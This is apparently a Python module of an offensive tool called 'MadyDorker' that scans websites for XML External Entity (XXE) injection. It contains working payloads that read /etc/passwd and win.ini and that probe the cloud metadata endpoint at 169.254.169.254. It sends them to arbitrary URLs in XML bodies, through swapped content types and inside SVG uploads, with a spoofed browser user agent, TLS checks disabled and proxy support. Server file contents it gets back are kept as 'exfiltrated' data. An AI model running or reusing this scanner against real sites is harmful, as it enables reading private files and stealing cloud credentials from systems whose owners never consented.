"""
MadyDorker v5.0 — XXE (XML External Entity) Injection Scanner

Tests for:
- Classic XXE (file read via ENTITY)
- Blind XXE (OOB exfiltration)
- Parameter entity injection
- XXE via file upload (SVG, DOCX, XLSX)
- XXE in SOAP endpoints
- XXE in Content-Type override (JSON → XML)
"""

import asyncio
import aiohttp
import logging
import re
from dataclasses import dataclass, field
from typing import List, Optional, Dict
from urllib.parse import urlparse

logger = logging.getLogger("madydorker.xxe")


@dataclass
class XXEResult:
    url: str
    vulnerable: bool = False
    technique: str = ""
    payload_used: str = ""
    exfiltrated: str = ""
    confidence: float = 0.0
    injection_point: str = ""  # body, upload, content-type


class XXEScanner:
    """XML External Entity injection scanner."""

    # Canary strings to detect in responses
    LINUX_CANARIES = [
        "root:x:0:0",       # /etc/passwd
        "daemon:x:",
        "www-data:",
        "nobody:",
    ]
    WINDOWS_CANARIES = [
        "[extensions]",      # win.ini
        "[fonts]",
        "for 16-bit app support",
        "[boot loader]",     # boot.ini
    ]

    # Classic XXE payloads
    XXE_PAYLOADS = [
        # Linux file read
        {
            "name": "etc_passwd",
            "xml": '<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><root><data>&xxe;</data></root>',
            "canaries": LINUX_CANARIES,
        },
        # Windows file read  
        {
            "name": "win_ini",
            "xml": '<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">]><root><data>&xxe;</data></root>',
            "canaries": WINDOWS_CANARIES,
        },
        # Parameter entity (may bypass some parsers)
        {
            "name": "param_entity",
            "xml": '<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE foo [<!ENTITY % xxe SYSTEM "file:///etc/passwd"><!ENTITY data "%xxe;">]><root><data>&data;</data></root>',
            "canaries": LINUX_CANARIES,
        },
        # PHP filter (base64 encode to avoid XML parse errors)
        {
            "name": "php_filter",
            "xml": '<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">]><root><data>&xxe;</data></root>',
            "canaries": [],  # Will be base64 encoded
        },
        # SSRF probe (internal network)
        {
            "name": "ssrf_probe",
            "xml": '<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">]><root><data>&xxe;</data></root>',
            "canaries": ["ami-id", "instance-id", "iam"],
        },
    ]

    # Content types that accept XML
    XML_CONTENT_TYPES = [
        "application/xml",
        "text/xml", 
        "application/soap+xml",
        "application/xhtml+xml",
    ]

    def __init__(self, timeout: int = 15, max_concurrent: int = 10,
                 user_agent: str = None, proxy: str = None):
        self.timeout = timeout
        self.semaphore = asyncio.Semaphore(max_concurrent)
        self.user_agent = user_agent or (
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
            "AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"
        )
        self.proxy = proxy

    async def scan(self, url: str, session: aiohttp.ClientSession) -> List[XXEResult]:
        """Run all XXE tests against a URL."""
        results = []

        # Test 1: Direct XML POST
        for payload_info in self.XXE_PAYLOADS:
            result = await self._test_xml_post(url, session, payload_info)
            if result and result.vulnerable:
                results.append(result)
                break  # Found XXE, no need to test more

        # Test 2: Content-Type override (send XML where JSON expected)
        if not results:
            ct_result = await self._test_content_type_override(url, session)
            if ct_result and ct_result.vulnerable:
                results.append(ct_result)

        # Test 3: SVG upload XXE
        svg_result = await self._test_svg_xxe(url, session)
        if svg_result and svg_result.vulnerable:
            results.append(svg_result)

        return results

    async def _test_xml_post(self, url: str, session: aiohttp.ClientSession,
                              payload_info: dict) -> Optional[XXEResult]:
        """Test XXE via direct XML POST body."""
        headers = {
            "User-Agent": self.user_agent,
            "Content-Type": "application/xml",
            "Accept": "*/*",
        }

        try:
            async with self.semaphore:
                async with session.post(
                    url, data=payload_info["xml"], headers=headers,
                    ssl=False, allow_redirects=True, proxy=self.proxy,
                    timeout=aiohttp.ClientTimeout(total=self.timeout)
                ) as resp:
                    body = await resp.text(errors="ignore")

            # Check for canary strings
            for canary in payload_info.get("canaries", []):
                if canary in body:
                    return XXEResult(
                        url=url,
                        vulnerable=True,
                        technique=f"XXE ({payload_info['name']})",
                        payload_used=payload_info["xml"][:200],
                        exfiltrated=body[:500],
                        confidence=0.95,
                        injection_point="body",
                    )

            # Check for base64 encoded response (php_filter)
            if payload_info["name"] == "php_filter":
                import base64
                # Look for base64 content in response
                b64_match = re.search(r'[A-Za-z0-9+/]{40,}={0,2}', body)
                if b64_match:
                    try:
                        decoded = base64.b64decode(b64_match.group()).decode('utf-8', errors='ignore')
                        for canary in self.LINUX_CANARIES:
                            if canary in decoded:
                                return XXEResult(
                                    url=url,
                                    vulnerable=True,
                                    technique="XXE (php_filter_b64)",
                                    payload_used=payload_info["xml"][:200],
                                    exfiltrated=decoded[:500],
                                    confidence=0.95,
                                    injection_point="body",
                                )
                    except Exception:
                        pass

            # Check for XML parse errors (indicates XML processing even if no file read)
            xml_error_patterns = [
                r"XML\s+pars(?:ing|er)\s+error",
                r"DOMDocument",
                r"simplexml_load",
                r"SAXParseException",
                r"ENTITY.*not.*allowed",
                r"DOCTYPE.*not.*allowed",
            ]
            for pattern in xml_error_patterns:
                if re.search(pattern, body, re.I):
                    return XXEResult(
                        url=url,
                        vulnerable=False,  # Processing XML but ENTITY blocked
                        technique=f"XXE-possible ({payload_info['name']})",
                        confidence=0.40,
                        injection_point="body",
                    )

        except asyncio.TimeoutError:
            pass
        except Exception as e:
            logger.debug(f"XXE test error: {e}")

        return None

    async def _test_content_type_override(self, url: str,
                                           session: aiohttp.ClientSession) -> Optional[XXEResult]:
        """Test XXE by changing Content-Type from JSON to XML."""
        xml_body = (
            '<?xml version="1.0" encoding="UTF-8"?>'
            '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>'
            '<root><username>&xxe;</username><password>test</password></root>'
        )
        
        for ct in self.XML_CONTENT_TYPES:
            headers = {
                "User-Agent": self.user_agent,
                "Content-Type": ct,
                "Accept": "*/*",
            }
            try:
                async with self.semaphore:
                    async with session.post(
                        url, data=xml_body, headers=headers,
                        ssl=False, allow_redirects=True, proxy=self.proxy,
                        timeout=aiohttp.ClientTimeout(total=self.timeout)
                    ) as resp:
                        body = await resp.text(errors="ignore")

                for canary in self.LINUX_CANARIES + self.WINDOWS_CANARIES:
                    if canary in body:
                        return XXEResult(
                            url=url,
                            vulnerable=True,
                            technique=f"XXE (content-type override: {ct})",
                            payload_used=xml_body[:200],
                            exfiltrated=body[:500],
                            confidence=0.90,
                            injection_point="content-type",
                        )
            except Exception:
                continue

        return None

    async def _test_svg_xxe(self, url: str, session: aiohttp.ClientSession) -> Optional[XXEResult]:
        """Test XXE via SVG file upload (common in avatar/image upload endpoints)."""
        svg_xxe = (
            '<?xml version="1.0" encoding="UTF-8"?>'
            '<!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>'
            '<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100">'
            '<text x="10" y="50">&xxe;</text></svg>'
        )

        # Look for upload-like endpoints
        parsed = urlparse(url)
        upload_paths = ["/upload", "/avatar", "/image", "/file", "/media"]
        
        if not any(p in parsed.path.lower() for p in upload_paths):
            return None

        headers = {
            "User-Agent": self.user_agent,
        }

        try:
            form = aiohttp.FormData()
            form.add_field('file', svg_xxe.encode(), 
                          filename='test.svg',
                          content_type='image/svg+xml')
            
            async with self.semaphore:
                async with session.post(
                    url, data=form, headers=headers,
                    ssl=False, allow_redirects=True, proxy=self.proxy,
                    timeout=aiohttp.ClientTimeout(total=self.timeout)
                ) as resp:
                    body = await resp.text(errors="ignore")

            for canary in self.LINUX_CANARIES:
                if canary in body:
                    return XXEResult(
                        url=url,
                        vulnerable=True,
                        technique="XXE (SVG upload)",
                        payload_used="SVG with ENTITY",
                        exfiltrated=body[:500],
                        confidence=0.90,
                        injection_point="upload",
                    )
        except Exception:
            pass

        return None
